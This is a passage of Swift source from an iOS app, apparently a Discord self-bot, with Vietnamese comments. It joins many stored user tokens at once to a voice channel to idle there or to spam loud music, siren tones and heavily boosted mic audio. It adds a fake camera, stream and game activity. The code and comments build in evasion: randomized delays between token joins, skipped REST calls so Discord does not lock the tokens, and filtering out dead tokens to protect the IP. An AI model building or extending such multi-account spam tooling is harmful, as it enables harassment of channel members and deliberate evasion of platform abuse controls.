                    if TreoRoomLiveMicManager.shared.isEnabled && !TreoRoomLiveMicManager.shared.isMuted {
                        session?.setSpeaking(true)
                        session?.primeSpeakingChannel()
                    }
                }
            }
            session.onGoLiveReady = { [weak self] in
                Task { @MainActor [weak self] in
                    guard let self = self, self.isRunning else { return }
                    self.goLiveEngine.requestKeyFrame()
                }
            }
            session.onRequestCamKeyFrame = { [weak self] in
                self?.fakeCamEngine.requestKeyFrame()
            }
            session.onRequestGoLiveKeyFrame = { [weak self] in
                self?.goLiveEngine.requestKeyFrame()
            }
            newSessions.append(session)
        }
        self.sessions = newSessions

        let initialCamOn = self.isCamEnabled && self.camMedia != nil
        let initialStreamOn = self.isStreamEnabled && self.streamMedia != nil
        let initialMute = self.selfMute
        let initialDeaf = self.selfDeaf

        if initialStreamOn {
            self.reconcileStream()
        }
        if initialCamOn {
            self.reconcileCam()
        }

        // Nối lần lượt từng token cách nhau 300ms sau khi xác thực key chức năng Voice với server CLF
        joinTask?.cancel()
        joinTask = Task { @MainActor [weak self] in
            guard let self = self else { return }
            let parallelOK = await MultiTaskCoordinator.shared.verifyParallelPermissionOnServer(
                group: .voice,
                displayLabel: "Treo Room 24/7"
            )
            guard parallelOK else {
                self.addLog("⛔ Máy chủ Cloudflare từ chối chạy song song cho Treo Room")
                self.stopTreo()
                return
            }
            let authorized = await LicenseManager.shared.authorizeFeature(.voice)
            guard authorized else {
                self.addLog("❌ Xác thực bản quyền chức năng Treo Voice thất bại")
                self.stopTreo()
                return
            }
            for (idx, session) in newSessions.enumerated() {
                if Task.isCancelled || !self.isRunning { break }
                if FakeGameManager.shared.enabledInTreoRoom {
                    let act = await FakeGameManager.shared.buildActivityPayload(scope: .voice, token: session.token, resetStartTime: idx == 0)
                    session.setCustomGameActivity(act)
                }
                let curGid = idx == 0 ? guildId : self.activeResolvedGuildId
                session.start(
                    guildId: curGid,
                    channelId: channelId,
                    mute: initialMute,
                    deaf: initialDeaf,
                    video: self.isCamEnabled && self.camMedia != nil,
                    enableVideo: true
                )
                if idx + 1 < newSessions.count {
                    let jitterNs = UInt64(Double.random(in: 1.40...2.20) * 1_000_000_000)
                    try? await Task.sleep(nanoseconds: jitterNs)
                }
            }
        }

        timer?.invalidate()
        timer = Timer.scheduledTimer(withTimeInterval: 1.0, repeats: true) { [weak self] _ in
            Task { @MainActor [weak self] in
                guard let self = self, self.isRunning else { return }
                self.elapsedSeconds += 1
                if self.elapsedSeconds % 2 == 0 {
                    self.syncVoiceNowPlaying()
                }
            }
        }
    }

    func syncVoiceNowPlaying() {
        guard isRunning else { return }
        let joinedCount = sessions.filter { $0.isJoined }.count
        var flags: [String] = []
        if isStreamEnabled { flags.append("LIVE") }
        if isCamEnabled { flags.append("CAM") }
        if selfMute { flags.append("MUTE") }
        let badgeStr = flags.isEmpty ? "" : " • " + flags.joined(separator: "/")
        NowPlayingHelper.shared.updateSession(
            .treoVoice,
            title: "Treo Voice • \(activeChannelName)",
            detail: "\(joinedCount)/\(sessions.count) token • \(formatDuration(elapsedSeconds))\(badgeStr)",
            isPaused: selfMute,
            elapsedTime: Double(elapsedSeconds),
            duration: 0,
            isLiveStream: true
        )
    }

    func setAppInBackground(_ inBackground: Bool) {
        H264FullVideoCacheManager.shared.setAppInBackground(inBackground)
        goLiveEngine.setBackgroundMode(inBackground)
        fakeCamEngine.setBackgroundMode(inBackground)
        if inBackground && isRunning {
            BackgroundManager.shared.start(tag: "treo")
        } else if !inBackground && isRunning {
            goLiveEngine.requestKeyFrame()
            fakeCamEngine.requestKeyFrame()
        }
    }

    func stopTreo() {
        joinTask?.cancel()
        joinTask = nil
        goLiveEngine.stop()
        fakeCamEngine.stop()
        timer?.invalidate()
        timer = nil

        audioSessionsBox.set([])

        for s in sessions {
            s.stop()
        }
        sessions.removeAll()
        isRunning = false
        TreoRoomLiveMicManager.shared.stopInTreoRoom(restoreSession: false)
        NowPlayingHelper.shared.endSession(.treoVoice)
        BackgroundManager.shared.stop(tag: "treo")
        MultiTaskCoordinator.shared.unregisterActive(.voice)
        if !(MusicStreamManager.shared.isPlaying && !MusicStreamManager.shared.isPaused && !MusicStreamManager.shared.isMicMuted && MusicStreamManager.shared.sourceMode.usesMicrophone) {
            LiveMicCaptureEngine.shared.stopCapture(restorePlaybackSession: false)
            BackgroundManager.shared.releaseMicrophoneAndSyncSession()
        }
        addLog("Đã dừng treo room, Fake Cam, Go Live và tắt Mic.")
    }

    func updateToggles(mute: Bool, deaf: Bool, video: Bool) {
        self.selfMute = mute
        self.selfDeaf = deaf
        self.selfVideo = video
        for s in sessions {
            s.updateToggles(mute: mute, deaf: deaf, video: video)
        }
        syncVoiceNowPlaying()
    }

    func setSpeaking(_ speaking: Bool) {
        for s in sessions {
            s.setSpeaking(speaking)
        }
    }

    func broadcastOpusPacket(_ opusData: Data) {
        for s in sessions {
            s.sendOpusPacket(opusData)
        }
    }

    func addLog(_ msg: String) {
        let entry = VoiceLogEntry(timestamp: Date(), message: msg)
        logs.insert(entry, at: 0)
        if logs.count > 100 { logs.removeLast() }
    }

    func formatDuration(_ s: Int) -> String {
        let h = s / 3600
        let m = (s % 3600) / 60
        let sec = s % 60
        if h > 0 {
            return String(format: "%02d:%02d:%02d", h, m, sec)
        }
        return String(format: "%02d:%02d", m, sec)
    }
}

// ==============================================================================
// MARK: - MUSIC STREAM MANAGER (HỆ THỐNG TIÊN NGHỊCH [XẢ CHA - ĐỘC TÔN] - MAKE SUPER VIP)
// ==============================================================================
@MainActor
final class MusicStreamManager: NSObject, ObservableObject, AVAudioPlayerDelegate {
    static let shared = MusicStreamManager()

    @Published var isPlaying = false
    @Published var isPaused = false
    @Published var statusText = "⛩️ Bế quan (Chưa hoạt động)"
    @Published var logs: [VoiceRoomLog] = []

    // Trận pháp Đạo Hữu (Đa Token / 1 Token)
    @Published var multiTokenMode: Bool = true // Mặc định chạy cả dàn token như Make Super VIP
    @Published var selectedToken: TokenInfo? = nil
    @Published var customToken: String = ""
    @Published var targetChannelId: String = ""
    @Published var selectedGuild: Guild? = nil
    @Published var selectedChannel: Channel? = nil

    // Linh Hồn Hàng Đợi (Playlist Queue)
    @Published var playlist: [PlaylistItem] = []
    @Published var currentTrackIndex: Int = 0
    @Published var currentSongTitle = "Chưa nạp pháp bảo nhạc"
    @Published var audioFileURL: URL? = nil
    @Published var currentTime: Double = 0
    @Published var duration: Double = 0
    @Published var visualizerLevels: [CGFloat] = [0.2, 0.4, 0.7, 0.3, 0.9, 0.5, 0.8, 0.4]

    // Chế độ Nguồn Phát: Xả Nhạc / Nói Qua Mic Trực Tiếp / Nhạc + Mic
    @Published var sourceMode: AudioSourceMode = .musicOnly {
        didSet {
            rtState.update { $0.sourceMode = sourceMode }
            handleSourceModeChangeWhileRunning()
        }
    }

    // Cấu hình Thu Mic Trực Tiếp & Đổi Giọng & Định Vị Tai Nghe Trái/Phải/8D
    @Published var isMicMuted: Bool = false {
        didSet {
            rtState.update { $0.isMicMuted = isMicMuted }
            syncMicHardwareState()
        }
    }
    @Published var micGainDb: Float = 30.0 { // Pre-Amp Thu Mic theo dB: -6 dB ... +1000 dB
        didSet { rtState.update { $0.micGainDb = micGainDb } }
    }
    @Published var micNoiseGate: Float = 0.0004 {
        didSet { rtState.update { $0.micNoiseGate = micNoiseGate } }
    }
    @Published var autoDuckMusic: Bool = true {
        didSet { rtState.update { $0.autoDuckMusic = autoDuckMusic } }
    }
    @Published var micInputLevel: Float = 0.0
    @Published var outputDbFS: Float = -60.0

    @Published var voicePreset: VoiceChangerPreset = .normal {
        didSet { rtState.update { $0.voicePreset = voicePreset } }
    }
    @Published var pitchSemitones: Float = 0.0 { // -12 ... +12 bán cung
        didSet { rtState.update { $0.pitchSemitones = pitchSemitones } }
    }
    @Published var echoAmount: Float = 0.0 { // 0.0 ... 2.5
        didSet { rtState.update { $0.echoAmount = echoAmount } }
    }
    @Published var reverbStyle: ReverbStyle = .studioHall {
        didSet { rtState.update { $0.reverbStyle = reverbStyle } }
    }
    @Published var earMode: StereoEarMode = .center {
        didSet { rtState.update { $0.earMode = earMode } }
    }
    @Published var manualPan: Float = 0.0 { // -1.0 (100% Trái) ... +1.0 (100% Phải)
        didSet { rtState.update { $0.manualPan = manualPan } }
    }
    @Published var isUserScrubbing: Bool = false

    // Cấu hình âm thanh Studio Multiband Chống Rè theo Decibel (Volume tới 500%, Boost tới +1000 dB, Bass tới +200, Vang tới 200%!)
    @Published var volume: Float = 1.2 {
        didSet {
            localPlayer?.volume = min(1.0, volume)
            rtState.update { $0.volume = volume }
        }
    }
    @Published var boostDb: Float = 20.0 { // Công suất khuếch đại Xả Mic / Nhạc: 0 dB -> +1000 dB
        didSet { rtState.update { $0.boostDb = boostDb } }
    }
    @Published var vocalClarity: Float = 1.45 { // Độ rõ lời & tách giọng hát: 0.5 -> 2.4 (mặc định 145% nét căng!)
        didSet { rtState.update { $0.vocalClarity = vocalClarity } }
    }
    @Published var bassAmount: Float = 30.0 {
        didSet { rtState.update { $0.bassAmount = bassAmount } }
    }
    @Published var isCleanMode: Bool = false {
        didSet { rtState.update { $0.isCleanMode = isCleanMode } }
    }
    @Published var isMaxMode: Bool = false {
        didSet { rtState.update { $0.isMaxMode = isMaxMode } }
    }
    @Published var playbackSpeed: Float = 1.0 {
        didSet { rtState.update { $0.playbackSpeed = playbackSpeed } }
    }
    @Published var audioFX: SpamAudioFX = .normal {
        didSet { rtState.update { $0.audioFX = audioFX } }
    }
    @Published var loopMode: PlaylistLoopMode = .loopAll
    @Published var playLocalSpeaker: Bool = false

    // Dàn phiên âm thanh & Luồng Thời Gian Thực Mach 20.000ms (0% giật lag!)
    @Published var activeSessions: [VoiceGatewaySession] = [] {
        didSet { rtState.update { $0.sessions = activeSessions } }
    }
    @Published var isTrackReady: Bool = false
    private let rtState = RealtimeMusicEngineState()
    private var realtimeThread: Thread?
    private var trackGenCounter: UInt64 = 0
    var currentDecoder: AudioTrackDecoder? {
        didSet {
            trackGenCounter &+= 1
            let dec = currentDecoder
            let gen = trackGenCounter
            isTrackReady = (dec != nil && !(dec?.leftSamples.isEmpty ?? true))
            rtState.update {
                $0.decoder = dec
                $0.trackGeneration = gen
            }
            rtState.requestSeek(sampleIndex: 0)
        }
    }
    private var streamFrameIndex = 0
    private var localPlayer: AVAudioPlayer?
    private var activeResolvedGuildId: String = ""

    private override init() {
        super.init()
    }

    private func syncMicHardwareState() {
        let shouldCapture = isPlaying && !isPaused && !isMicMuted && sourceMode.usesMicrophone
        if shouldCapture {
            if !LiveMicCaptureEngine.shared.isCapturing {
                try? LiveMicCaptureEngine.shared.startCapture()
            }
        } else {
            micInputLevel = 0
            let treoStillUsing = TreoRoomLiveMicManager.shared.isEnabled && !TreoRoomLiveMicManager.shared.isMuted && VoiceRoomManager.shared.isRunning
            if !treoStillUsing && LiveMicCaptureEngine.shared.isCapturing {
                LiveMicCaptureEngine.shared.stopCapture(restorePlaybackSession: true)
            }
        }
    }

    private func handleSourceModeChangeWhileRunning() {
        guard isPlaying else {
            micInputLevel = 0
            let treoStillUsing = TreoRoomLiveMicManager.shared.isEnabled && !TreoRoomLiveMicManager.shared.isMuted && VoiceRoomManager.shared.isRunning
            if !treoStillUsing && LiveMicCaptureEngine.shared.isCapturing {
                LiveMicCaptureEngine.shared.stopCapture(restorePlaybackSession: true)
            }
            return
        }
        if sourceMode.usesMicrophone {
            Task { @MainActor in
                if TreoRoomLiveMicManager.shared.isEnabled {
                    TreoRoomLiveMicManager.shared.stopInTreoRoom(restoreSession: false)
                }
                if self.sourceMode == .musicAndMic && !RemoteFeatureVault.shared.hasValidPermit(for: .music) {
                    let authorizedMusic = await LicenseManager.shared.authorizeFeature(.music)
                    guard authorizedMusic else {
                        self.addLog("❌ Server Cloudflare từ chối xác thực chức năng Xả Nhạc!")
                        self.statusText = "❌ Key chưa mở khóa chức năng Xả Nhạc"
                        self.sourceMode = .liveMicOnly
                        return
                    }
                }
                let authorizedMic = await LicenseManager.shared.authorizeFeature(.liveMic)
                guard authorizedMic else {
                    self.addLog("❌ Server Cloudflare từ chối xác thực chức năng Nói Qua Mic!")
                    self.statusText = "❌ Xác thực quyền Nói Qua Mic trên Cloudflare thất bại"
                    self.sourceMode = .musicOnly
                    return
                }
                let granted = await LiveMicCaptureEngine.requestPermission()
                guard granted else {
                    self.addLog("❌ Chưa cấp quyền Microphone trong Cài đặt iPhone!")
                    self.statusText = "❌ Cần bật quyền Microphone cho ứng dụng"
                    self.sourceMode = .musicOnly
                    return
                }
                guard self.isPlaying, !self.isPaused, !self.isMicMuted, self.sourceMode.usesMicrophone else {
                    self.syncMicHardwareState()
                    return
                }
                do {
                    try LiveMicCaptureEngine.shared.startCapture()
                    self.addLog("🎙️ Đã bật thu giọng trực tiếp qua Mic iPhone (\(self.sourceMode.rawValue))!")
                    self.statusText = "🎙️ Đang phát trực tiếp: \(self.sourceMode.rawValue)"
                } catch {
                    self.addLog("⚠️ Không mở được Mic: \(error.localizedDescription)")
                }
            }
        } else {
            syncMicHardwareState()
            if !RemoteFeatureVault.shared.hasValidPermit(for: .music) {
                Task { @MainActor in
                    let authorizedMusic = await LicenseManager.shared.authorizeFeature(.music)
                    if !authorizedMusic && self.isPlaying {
                        self.addLog("❌ Key chưa mở khóa chức năng Xả Nhạc!")
                        self.sourceMode = .liveMicOnly
                    }
                }
            }
            statusText = "🔥 Đang xả: \(currentSongTitle)"
        }
    }

    var currentTrack: PlaylistItem? {
        guard currentTrackIndex >= 0 && currentTrackIndex < playlist.count else { return nil }
        return playlist[currentTrackIndex]
    }

    func addLog(_ msg: String) {
        let log = VoiceLogEntry(id: UUID(), timestamp: Date(), message: msg)
        logs.append(log)
        if logs.count > 100 { logs.removeFirst(logs.count - 100) }
    }

    // MARK: - PLAYLIST QUEUE MANAGEMENT
    func addFiles(urls: [URL]) {
        let fm = FileManager.default
        let cacheDir = fm.urls(for: .cachesDirectory, in: .userDomainMask).first?.appendingPathComponent("SpamAudio", isDirectory: true)
        if let dir = cacheDir {
            try? fm.createDirectory(at: dir, withIntermediateDirectories: true)
        }

        var addedCount = 0
        for url in urls {
            let accessed = url.startAccessingSecurityScopedResource()
            defer {
                if accessed { url.stopAccessingSecurityScopedResource() }
            }

            var finalURL = url
            if let dir = cacheDir {
                let safeName = "\(UUID().uuidString.prefix(8))_\(url.lastPathComponent)"
                let dest = dir.appendingPathComponent(safeName)
                if (try? fm.copyItem(at: url, to: dest)) != nil {
                    finalURL = dest
                }
            }

            let title = url.deletingPathExtension().lastPathComponent
            let asset = AVURLAsset(url: finalURL)
            let dur = CMTimeGetSeconds(asset.duration)
            let durationSeconds = (dur.isNaN || dur.isInfinite) ? 0 : dur
            let item = PlaylistItem(
                id: UUID(),
                title: title,
                url: finalURL,
                durationSeconds: durationSeconds,
                isPreset: false,
                preset: nil
            )
            playlist.append(item)
            addedCount += 1
        }
        addLog("📥 Đã nạp thêm \(addedCount) pháp bảo vào Linh Hồn Hàng Đợi (Tổng: \(playlist.count) bài)")
        statusText = "Đã có \(playlist.count) pháp bảo trong hàng đợi"

        if currentDecoder == nil && !playlist.isEmpty {
            selectTrack(index: 0)
        }
    }

    func addPreset(_ preset: MusicPreset) {
        let item = PlaylistItem(
            id: UUID(),
            title: preset.rawValue,
            url: nil,
            durationSeconds: 6.0,
            isPreset: true,
            preset: preset
        )
        playlist.append(item)
        addLog("📥 Đã nạp pháp bảo mẫu VIP: \(preset.rawValue)")
        if currentDecoder == nil {
            selectTrack(index: playlist.count - 1)
        }
    }

    func addAllPresets() {
        for p in MusicPreset.allCases {
            addPreset(p)
        }
    }

    func removeTrack(id: UUID) {
        if let idx = playlist.firstIndex(where: { $0.id == id }) {
            playlist.remove(at: idx)
            if playlist.isEmpty {
                stopSpam()
                currentDecoder = nil
                currentSongTitle = "Chưa nạp pháp bảo nhạc"
                audioFileURL = nil
                duration = 0
                currentTime = 0
                statusText = "Linh hồn hàng đợi đang trống rỗng"
            } else if currentTrackIndex >= playlist.count {
                selectTrack(index: playlist.count - 1)
            } else if currentTrackIndex == idx {
                selectTrack(index: currentTrackIndex)
            }
        }
    }

    func clearPlaylist() {
        stopSpam()
        playlist.removeAll()
        currentDecoder = nil
        currentSongTitle = "Chưa nạp pháp bảo nhạc"
        audioFileURL = nil
        duration = 0
        currentTime = 0
        statusText = "Đã giải tán toàn bộ hàng đợi nhạc"
        addLog("🗑️ Đã xóa sạch Linh Hồn Hàng Đợi")
    }

    func selectTrack(index: Int) {
        guard index >= 0 && index < playlist.count else { return }
        currentTrackIndex = index
        let item = playlist[index]
        currentSongTitle = item.title
        audioFileURL = item.url
        streamFrameIndex = 0
        currentTime = 0

        if item.isPreset, let preset = item.preset {
            generatePresetSamples(preset)
        } else if let url = item.url {
            loadDecoder(url: url)
        }
    }

    func playNext() {
        guard !playlist.isEmpty else { return }
        switch loopMode {
        case .loopOne:
            streamFrameIndex = 0
            currentTime = 0
            rtState.requestSeek(sampleIndex: 0)
            localPlayer?.currentTime = 0
        case .loopAll:
            let next = (currentTrackIndex + 1) % playlist.count
            selectTrack(index: next)
        case .shuffle:
            if playlist.count > 1 {
                var r = Int.random(in: 0..<playlist.count)
                if r == currentTrackIndex { r = (r + 1) % playlist.count }
                selectTrack(index: r)
            } else {
                streamFrameIndex = 0
                currentTime = 0
                rtState.requestSeek(sampleIndex: 0)
                localPlayer?.currentTime = 0
            }
        }
    }

    func playPrevious() {
        guard !playlist.isEmpty else { return }
        let prev = (currentTrackIndex - 1 + playlist.count) % playlist.count
        selectTrack(index: prev)
    }

    // MARK: - AUDIO DECODING
    private func loadDecoder(url: URL) {
        statusText = "Đang nạp: \(url.deletingPathExtension().lastPathComponent)..."
        Task.detached { [weak self] in
            guard let self = self else { return }
            if let decoder = AudioTrackDecoder(url: url) {
                await MainActor.run {
                    self.currentDecoder = decoder
                    self.duration = decoder.durationSeconds
                    self.currentTime = 0
                    self.statusText = self.isPlaying ? "🔥 Đang xả: \(self.currentSongTitle)" : "Đã sẵn sàng: \(self.currentSongTitle)"
                    if self.isPlaying { self.syncMusicNowPlaying() }
                    if self.playLocalSpeaker {
                        self.setupLocalPlayer(url: url)
                        if self.isPlaying && !self.isPaused {
                            self.localPlayer?.play()
                        }
                    }
                }
            } else {
                await MainActor.run {
                    self.statusText = "❌ Lỗi định dạng pháp bảo không hỗ trợ"
                }
            }
        }
    }

    private func generatePresetSamples(_ preset: MusicPreset) {
        let sampleRate: Double = 48000.0
        let toneDuration: Double = 6.0
        let frameCount = Int(sampleRate * toneDuration)
        var left = [Float]()
        var right = [Float]()
        left.reserveCapacity(frameCount)
        right.reserveCapacity(frameCount)

        for i in 0..<frameCount {
            let t = Double(i) / sampleRate
            var sample: Float = 0
            switch preset {
            case .djVinahouse:
                let beat = fmod(t * (132.0 / 60.0), 1.0)
                let kick = beat < 0.15 ? sin(Float(2 * Double.pi * 55 * t) * (1.0 - Float(beat / 0.15))) : 0
                let lead = sin(Float(2 * Double.pi * 440 * t)) * 0.3
                sample = Float(kick * 0.7) + lead
            case .bassBoost:
                sample = sin(Float(2 * Double.pi * 50 * t)) * 0.8 + sin(Float(2 * Double.pi * 100 * t)) * 0.2
            case .loFi:
                sample = (sin(Float(2 * Double.pi * 261.6 * t)) + sin(Float(2 * Double.pi * 329.6 * t)) + sin(Float(2 * Double.pi * 392.0 * t))) * 0.25
            case .trollSiren:
                let freq = 750.0 + 200.0 * sin(2 * Double.pi * 2.0 * t)
                sample = sin(Float(2 * Double.pi * freq * t)) * 0.5
            case .whiteNoise:
                sample = Float.random(in: -0.2...0.2)
            }
            let clamped = max(-1.0, min(1.0, sample))
            left.append(clamped)
            right.append(clamped)
        }

        let decoder = AudioTrackDecoder(left: left, right: right, durationSeconds: toneDuration)
        self.currentDecoder = decoder
        self.duration = toneDuration
        self.currentTime = 0
        self.statusText = self.isPlaying ? "🔥 Đang xả: \(preset.rawValue)" : "Đã chọn: \(preset.rawValue)"
        if self.isPlaying { self.syncMusicNowPlaying() }
    }

    private func setupLocalPlayer(url: URL) {
        do {
            BackgroundManager.shared.applyAudioSessionCategory()

            localPlayer = try AVAudioPlayer(contentsOf: url)
            localPlayer?.delegate = self
            localPlayer?.numberOfLoops = (loopMode == .loopOne) ? -1 : 0
            localPlayer?.volume = min(1.0, volume)
            localPlayer?.prepareToPlay()
        } catch {}
    }

    // MARK: - BẮT ĐẦU XẢ NHẠC & NÓI QUA MIC (ĐA TOKEN ĐỒNG LOẠT SIÊU MƯỢT)
    func startSpam(app: AppState) {
        if sourceMode != .liveMicOnly {
            guard let decoder = currentDecoder, !decoder.leftSamples.isEmpty else {
                statusText = "❌ Chưa chọn bài nhạc (hoặc chuyển sang chế độ Nói Qua Mic)"
                return
            }
        }

        let inputCID = targetChannelId.trimmingCharacters(in: .whitespacesAndNewlines)
        let channelId = !inputCID.isEmpty ? inputCID : (selectedChannel?.id ?? "")
        guard !channelId.isEmpty else {
            statusText = "❌ Vui lòng nhập Channel ID hoặc chọn phòng Voice"
            return
        }

        // Xác định danh sách Token tham chiến (chỉ lấy Token đang Live để không gửi mã chết lên Gateway làm liên lụy IP)
        var tokensToUse: [TokenInfo] = []
        if multiTokenMode {
            if !app.selectedTokenIds.isEmpty {
                tokensToUse = app.tokens.filter { app.selectedTokenIds.contains($0.id) && $0.isValid }
            } else if !app.tokens.isEmpty {
                tokensToUse = app.tokens.filter { $0.isValid }
            }
        } else {
            if let st = selectedToken, st.isValid {
                tokensToUse = [st]
            } else if !sanitizeDiscordToken(customToken).isEmpty {
                let t = sanitizeDiscordToken(customToken)
                tokensToUse = [TokenInfo(token: t, userId: extractUserId(from: t) ?? "", username: "Custom Token", avatarHash: nil, isValid: true)]
            } else if let at = app.activeToken, at.isValid {
                tokensToUse = [at]
            } else if let f = app.tokens.first(where: { $0.isValid }) {
                tokensToUse = [f]
            }
        }

        guard !tokensToUse.isEmpty else {
            statusText = "❌ Chưa có Token nào sẵn sàng xuất thủ"
            return
        }

        let musicTaskLabel = (sourceMode == .liveMicOnly) ? "Live Mic" : "Xả Nhạc"
        guard MultiTaskCoordinator.shared.preflightStart(group: .music, displayLabel: musicTaskLabel) else {
            statusText = "⛔ Không thể bắt đầu \(musicTaskLabel) (xung đột hoặc chưa mở Chạy Song Song)"
            return
        }

        stopSpam()

        isPlaying = true
        isPaused = false
        rtState.update { $0.isPaused = false }
        statusText = "⚡ Đang kết nối \(tokensToUse.count) Token vào phòng..."
        streamFrameIndex = 0
        currentTime = 0
        rtState.requestSeek(sampleIndex: 0)
        addLog("⚡ Khởi động [\(sourceMode.rawValue)]: Kết nối \(tokensToUse.count) Token vào phòng [\(channelId)]")

        let displayTitle = (sourceMode == .liveMicOnly) ? "🎙️ Nói Qua Mic Trực Tiếp" : currentSongTitle
        let reqMusicScopes: [FeatureScope] = (sourceMode == .liveMicOnly) ? [.liveMic] : (sourceMode == .musicAndMic ? [.music, .liveMic] : [.music])
        MultiTaskCoordinator.shared.registerActive(
            .music,
            label: musicTaskLabel,
            requiredScopes: reqMusicScopes,
            stopHandler: { [weak self] in self?.stopSpam() }
        )
        BackgroundManager.shared.start(tag: "music")
        NowPlayingHelper.shared.registerSession(
            NowPlayingSessionState(
                feature: .music,
                title: displayTitle,
                detail: "\(sourceMode.rawValue) • \(tokensToUse.count) token",
                controlsHint: "⏸ Tạm dừng/Phát • ◀◀/▶▶ Chuyển bài • Kéo tua",
                isPaused: false,
                elapsedTime: 0,
                duration: sourceMode == .liveMicOnly ? 0 : duration,
                isLiveStream: sourceMode == .liveMicOnly || duration <= 0,
                onPlay: { [weak self] in self?.resumeSpam() },
                onPause: { [weak self] in self?.pauseSpam() },
                onStop: { [weak self] in self?.stopSpam() },
                onNext: { [weak self] in self?.playNext() },
                onPrevious: { [weak self] in self?.playPrevious() },
                onSeek: { [weak self] sec in self?.seek(to: sec) }
            ),
            focus: true
        )

        let curMode = self.sourceMode
        let needsMusic = (curMode != .liveMicOnly)
        let primaryScope: FeatureScope = needsMusic ? .music : .liveMic

        Task { [weak self] in
            guard let self = self else { return }

            let parallelOK = await MultiTaskCoordinator.shared.verifyParallelPermissionOnServer(
                group: .music,
                displayLabel: musicTaskLabel
            )
            guard parallelOK else {
                await MainActor.run {
                    self.statusText = "⛔ Cloudflare từ chối chạy song song cho \(musicTaskLabel)"
                    self.stopSpam()
                }
                return
            }

            if curMode.usesMicrophone {
                if TreoRoomLiveMicManager.shared.isEnabled {
                    await MainActor.run { TreoRoomLiveMicManager.shared.stopInTreoRoom(restoreSession: false) }
                }
                let granted = await LiveMicCaptureEngine.requestPermission()
                guard granted else {
                    await MainActor.run {
                        self.statusText = "❌ Chưa cấp quyền Microphone trong Cài đặt iPhone!"
                        self.addLog("❌ Vui lòng bật quyền Microphone cho ứng dụng trong Cài đặt iOS")
                        self.stopSpam()
                    }
                    return
                }
            }

            if needsMusic {
                let authorized = await LicenseManager.shared.authorizeFeature(.music)
                guard authorized else {
                    await MainActor.run {
                        self.statusText = "❌ Xác thực bản quyền chức năng Xả Nhạc thất bại"
                        self.addLog("❌ Server từ chối quyền sử dụng chức năng Xả Nhạc")
                        self.stopSpam()
                    }
                    return
                }
            }

            if curMode.usesMicrophone {
                let authorizedMic = await LicenseManager.shared.authorizeFeature(.liveMic)
                guard authorizedMic else {
                    await MainActor.run {
                        self.statusText = "❌ Xác thực bản quyền Nói Qua Mic trên Cloudflare thất bại"
                        self.addLog("❌ Server Cloudflare từ chối quyền sử dụng chức năng Nói Qua Mic")
                        self.stopSpam()
                    }
                    return
                }
            }

            // Không gọi REST GET /channels/{id} trước khi mở Gateway để tránh bắn kép REST + Gateway gây Discord khoá Token!
            // Nếu chưa chọn sẵn Server, gói READY của Gateway sẽ tự trích xuất Guild ID trực tiếp từ d.guilds -> channels.
            let initialGid = await MainActor.run { () -> String in
                let g = (self.selectedChannel?.id == channelId) ? (self.selectedGuild?.id ?? "") : ""
                self.activeResolvedGuildId = g
                self.statusText = "Đang kết nối \(tokensToUse.count) Token vào kênh Voice UDP..."
                return g
            }

            var createdSessions: [VoiceGatewaySession] = []
            let parallelGameOn = await MainActor.run { FakeGameManager.shared.enabledInMusicStream }
            for (idx, token) in tokensToUse.enumerated() {
                let session = VoiceGatewaySession(tokenInfo: token, scope: primaryScope)
                if parallelGameOn {
                    let act = await FakeGameManager.shared.buildActivityPayload(scope: primaryScope, token: token.token, resetStartTime: idx == 0)
                    session.setCustomGameActivity(act)
                }
                session.onLog = { [weak self] msg in
                    DispatchQueue.main.async {
                        self?.addLog(msg)
                    }
                }
                session.onResolvedGuildId = { [weak self] gid in
                    Task { @MainActor [weak self] in
                        guard let self = self, self.activeResolvedGuildId.isEmpty, !gid.isEmpty else { return }
                        self.activeResolvedGuildId = gid
                    }
                }
                session.onVoiceUDPReady = { [weak self] in
                    Task { @MainActor [weak self] in
                        guard let self = self, self.isPlaying else { return }
                        let readyCnt = self.activeSessions.filter { $0.isVoiceUDPReady }.count
                        let modeLabel = self.sourceMode == .liveMicOnly ? "🎙️ Đang Nói Qua Mic" : "🔥 Đang xả: \(self.currentSongTitle)"
                        if !self.isPaused {
                            self.statusText = "\(modeLabel) (\(readyCnt) Token)"
                        }
                        self.syncMusicNowPlaying()
                    }
                }
                let curGid = idx == 0 ? initialGid : await MainActor.run { self.activeResolvedGuildId }
                session.start(
                    guildId: curGid,
                    channelId: channelId,
                    mute: false,
                    deaf: false,
                    video: false
                )
                createdSessions.append(session)
                if idx + 1 < tokensToUse.count {
                    let jitterNs = UInt64(Double.random(in: 1.40...2.20) * 1_000_000_000)
                    try? await Task.sleep(nanoseconds: jitterNs)
                }
            }

            await MainActor.run {
                self.activeSessions = createdSessions
            }

            var waited = 0
            while waited < 65 && self.isPlaying {
                let readyCount = createdSessions.filter { $0.isVoiceUDPReady }.count
                if readyCount > 0 && (readyCount == createdSessions.count || waited > 15) {
                    break
                }
                if createdSessions.allSatisfy({ $0.isFatalAuthRejected }) {
                    break
                }
                try? await Task.sleep(nanoseconds: 400_000_000)
                waited += 1
            }

            let readySessions = createdSessions.filter { $0.isVoiceUDPReady }
            guard !readySessions.isEmpty && self.isPlaying else {
                let allAuthRejected = !createdSessions.isEmpty && createdSessions.allSatisfy { $0.isFatalAuthRejected }
                await MainActor.run {
                    if self.isPlaying {
                        if allAuthRejected {
                            self.statusText = "❌ Discord từ chối xác thực Token (Mã 4004)"
                            self.addLog("❌ Đã dừng ngay do Gateway trả về lỗi xác thực 4004 (Token hết hạn hoặc bị Discord từ chối).")
                        } else {
                            self.statusText = "❌ Kết nối Voice thất bại (Hết thời gian chờ UDP)"
                            self.addLog("❌ Không thể thiết lập kênh UDP cho các Token")
                        }
                        self.stopSpam()
                    }
                }
                return
            }

            await MainActor.run {
                guard self.isPlaying else {
                    self.syncMicHardwareState()
                    return
                }
                if self.sourceMode.usesMicrophone && !self.isMicMuted && !self.isPaused {
                    do {
                        try LiveMicCaptureEngine.shared.startCapture()
                    } catch {
                        self.statusText = "❌ Lỗi khởi tạo Mic: \(error.localizedDescription)"
                        self.stopSpam()
                        return
                    }
                }

                let modeLabel = self.sourceMode == .liveMicOnly ? "🎙️ Đang Nói Qua Mic" : "🔥 Đang xả: \(self.currentSongTitle)"
                self.statusText = "\(modeLabel) (\(readySessions.count) Token)"
                self.addLog("🔥 Đã vào phòng thành công! \(readySessions.count)/\(createdSessions.count) Token bắt đầu phát đồng loạt siêu mượt!")

                for s in createdSessions {
                    s.setSpeaking(true)
                }
                for s in readySessions {
                    s.primeSpeakingChannel()
                }

                if self.playLocalSpeaker, self.sourceMode != .liveMicOnly, let url = self.audioFileURL {
                    self.setupLocalPlayer(url: url)
                    self.localPlayer?.play()
                }

